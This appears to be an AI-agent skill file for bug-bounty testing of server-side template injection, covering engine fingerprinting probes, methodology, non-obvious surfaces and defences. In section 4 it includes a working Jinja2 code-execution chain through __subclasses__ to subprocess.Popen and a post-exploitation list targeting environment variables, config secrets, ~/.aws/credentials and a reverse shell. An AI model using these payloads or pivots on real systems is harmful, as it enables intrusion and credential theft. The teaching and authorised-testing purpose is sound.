---
name: bb-ssti
description: "Template engines: Jinja2/Twig/Freemarker payloads, sandbox escape to RCE."
---

# SSTI — Server-Side Template Injection — Bug Bounty Skill

## Overview

Template engines are safe when untrusted input is passed **as a bound variable** into a fixed,
precompiled template: the value can only ever be data. Template injection happens when input instead
becomes **part of the template the engine compiles** — concatenated into a template string, supplied
as the template name or path, or authored directly by a user in a feature that renders their markup.
Now the engine evaluates the attacker's expressions.

**The distinction that governs everything: does input reach *compilation*, or only *rendering* as data?**
A value passed as data into a precompiled template is not template injection no matter how it renders.
Confirm the value reaches the engine's compile or eval step before proceeding — that is the
false-positive killer.

### The impact ladder

- **Floor** — expression evaluation and data disclosure.
- **Middle** — reading configuration and context variables, traversing object graphs to sensitive data.
- **Ceiling** — on many engines, **remote code execution** by walking object attributes to reach a
  runtime, a loader, or a process API, and by escaping whatever sandbox the engine offers.

The gap between floor and ceiling is large, which is why a confirmed expression evaluation is worth
pursuing to its limit before reporting.

## Techniques & Methodology

### 1. Establish that input reaches compilation

Determine whether the untrusted value is:

- compiled as part of a template (a dynamic template string, a user-chosen template name or path),
- user-authored markup that a render feature compiles,

versus merely bound as a variable into a fixed template. Only the first set is injectable.

### 2. Fingerprint the engine with an arithmetic probe

Start with an inert expression that produces a distinctive result — **never a destructive payload**:

```
${7*7}          -> 49 means the expression evaluated
{{7*7}}         -> 49
<%= 7*7 %>      -> 49
#{7*7}          -> 49
```

Then discriminate the engine with the string-multiplication trick, which behaves differently per
engine:

```
{{7*'7'}}  ->  "7777777"  =>  Jinja2 or Twig
{{7*'7'}}  ->  49         =>  Twig (and confirms Jinja2 is ruled out)
${7*7}                    =>  FreeMarker
<%= 7*7 %>                =>  ERB (Ruby)
```

Also probe `{{7*'7'}}` vs `{{'7'*7}}`, the `{% ... %}` block syntax, and `${{...}}` — the shape that
evaluates tells you the engine family.

**The full delimiter map**, since the wrapper is what identifies the engine family:

```
{{7*7}}          -> 49  = Jinja2 / Twig
${7*7}           -> 49  = FreeMarker / Velocity / Mako / Java EL
#{7*7}           -> 49  = Ruby (ERB string interpolation)
<%= 7*7 %>       -> 49  = ERB (Ruby)
*{7*7}           -> 49  = Spring Thymeleaf (SpEL selection)
@{7*7}           -> 49  = Thymeleaf (link expression)
<#assign x=7*7>${x}  -> 49  = FreeMarker assignment
```

**The string-multiplication discriminator**, which separates the two `{{ }}` engines:

```
{{7*'7'}}  ->  "7777777"  =>  Jinja2 (Python string repetition)
{{7*'7'}}  ->  49         =>  Twig (numeric coercion of '7')
```

Also test the specific syntax forms that confirm the less common engines:

```
Velocity:   #set( $x = 7 * 7 )   then reference $x
Thymeleaf:  ${T(java.lang.Math).PI}
SpEL:       *{7*7}
Mako:       ${self.module.__name__}
FreeMarker: <#assign x=7*7>${x}
```

### 3. Map the reachable capability before launching payloads

From a confirmed expression, determine **what the engine exposes** by reading, not by firing exploits:

- Configuration and context variables.
- Object graphs reachable from those variables (a common route to a class loader or a runtime handle).
- Methods the engine permits on those objects.
- Whether a sandbox exists, and what it restricts.

Assess the impact from what the engine and template context make *reachable* — this is far more
reliable than trying a payload list and watching for a hit.

### 4. Climb from evaluation to code execution

The general shape, engine-agnostic: reach an object you control the attributes of, walk the attribute
chain to a class, reach the class's constructor or a global function, and invoke a process or file API.

For Python/Jinja2 the productive routes are the standard object-graph traversal from a string or a
config object down to `__subclasses__` or a `__globals__` dictionary. For Ruby (ERB), backticks and
`system`. For Twig, the `_self` and filter chains. For FreeMarker, the `freemarker.template.utility`
class access.

**The `<subclasses>` index varies by Python version**, so do not hard-code it — enumerate and find the
index yourself:

```
# list every loaded subclass
{{''.__class__.__mro__[1].__subclasses__()}}

# look for subprocess.Popen in that list, note its index, then call it
{{''.__class__.__mro__[1].__subclasses__()[<INDEX>]('id', shell=True, stdout=-1).communicate()}}
```

Enumerate the index in the template itself, so you do not have to read the whole list by eye:

```
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in c.__name__ %}
    {{loop.index}}
  {% endif %}
{% endfor %}
```

That prints the index of the class you need; substitute it into the call. The same enumeration approach
applies to `__globals__` traversal when `__subclasses__` is filtered.

**After code execution, the pivot matters more than the shell.** The escalations worth taking
immediately:

```
1. /proc/self/environ        -> environment variables, often credentials
2. application config files  -> database passwords, API keys
3. ~/.aws/credentials        -> cloud credentials
4. a reverse shell           -> persistence (only where authorised)
```

The first two frequently turn an RCE report into cloud-credential compromise — check them before
writing up.

Prove the class with an **inert command** (an echo, a fixed delay, a DNS callback) rather than anything
destructive, and only on an instance you are authorised to run code on.

### 5. Look at non-obvious template surfaces

Template injection is not only a web form:

- A user-chosen **template name or path** (a theme selector, a report template picker).
- **Email templates** where a user-supplied name or subject is interpolated into the template.
- **PDF/document generators** that render a user-supplied template.
- **Notification and webhook bodies** built from a template with user content.
- **Server-side rendering** of user-authored markup (a "custom page" feature).

### 6. Check the defence that holds

- Untrusted input bound as a **variable**, never concatenated into template source.
- A **sandboxed** engine with a strict, audited allowlist of reachable objects.
- The template **name** chosen from a fixed set, not from input.
- Logic-less templates where the feature allows it.

A sandbox is only a defence if it names what is reachable — an unaudited sandbox is usually escapable.

## Payload / Script Library

Detection probes, inert by design:

```
${7*7}
{{7*7}}
<%= 7*7 %>
#{7*7}
```

Engine discrimination:

```
{{7*'7'}}    -> "7777777"  = Jinja2 or Twig
{{7*'7'}}    -> 49         = Twig
${7*7}                     = FreeMarker
<%= 7*7 %>                 = ERB (Ruby)
{% ... %}                  = Jinja2/Twig block syntax
```

Non-web surfaces to test with the same probes:

```
# template name / path parameter
?theme=default   ->  ?theme=<probe>
?template=report ->  ?template=<probe>

# email or notification template fields
subject / body / display name interpolated into a template

# PDF / document generators
a user-supplied "template" rendered to a document
```

## Tools

- **Burp Suite** — Repeater for the probe/discrimination sequence; Intruder to fuzz template-name
  parameters.
- **The engine's own documentation** — the authoritative source for what a given engine exposes; far
  better than a generic payload list.
- **An OOB listener** — the safe confirmation channel once you reach a network-capable primitive.
- **A local instance of the suspected engine** — test the syntax and sandbox behaviour offline before
  touching the target.

## Testing Checklist

- [ ] Identify every point where input could reach template compilation, not just rendering.
- [ ] Test template-name and template-path parameters.
- [ ] Test user-authored markup features.
- [ ] Test email, notification, webhook and PDF template surfaces.
- [ ] Send an inert arithmetic probe and confirm evaluation.
- [ ] Discriminate the engine with the string-multiplication and syntax probes.
- [ ] Read what the engine exposes before attempting escalation.
- [ ] Attempt the object-graph route to a process or file API on an authorised instance only.
- [ ] Confirm with an inert command or an OOB callback.
- [ ] Determine whether a sandbox exists and what it actually restricts.

## Notes & Edge Cases

- **A value rendered from a precompiled template is not injection**, however strange the output looks.
  Confirm compilation before claiming the class.
- **Never claim SSTI from a rendering oddity.** The discriminating test is that an *arithmetic
  expression evaluates*, not that a value appears in the page.
- **Prove the class with an inert expression, then climb.** Firing a destructive payload first is both
  risky and unnecessary — the arithmetic probe already proves the finding.
- **The engine's documentation beats a payload list.** What is exploitable depends entirely on what the
  specific engine and version expose; read it.
- **An unaudited sandbox is usually escapable.** If a sandbox is present, treat escaping it as part of
  the investigation rather than as a reason to stop.
- **Template injection in a document generator is easy to overlook** because the sink is a rendered
  file, not an HTTP response. Test "custom template" features wherever they exist.
- **Severity follows the ceiling you actually reached.** Expression evaluation alone is information
  disclosure; RCE is critical. State exactly which you demonstrated.
- **A confirmed case often reaches code execution**, so test on non-production infrastructure and keep
  the proof inert.
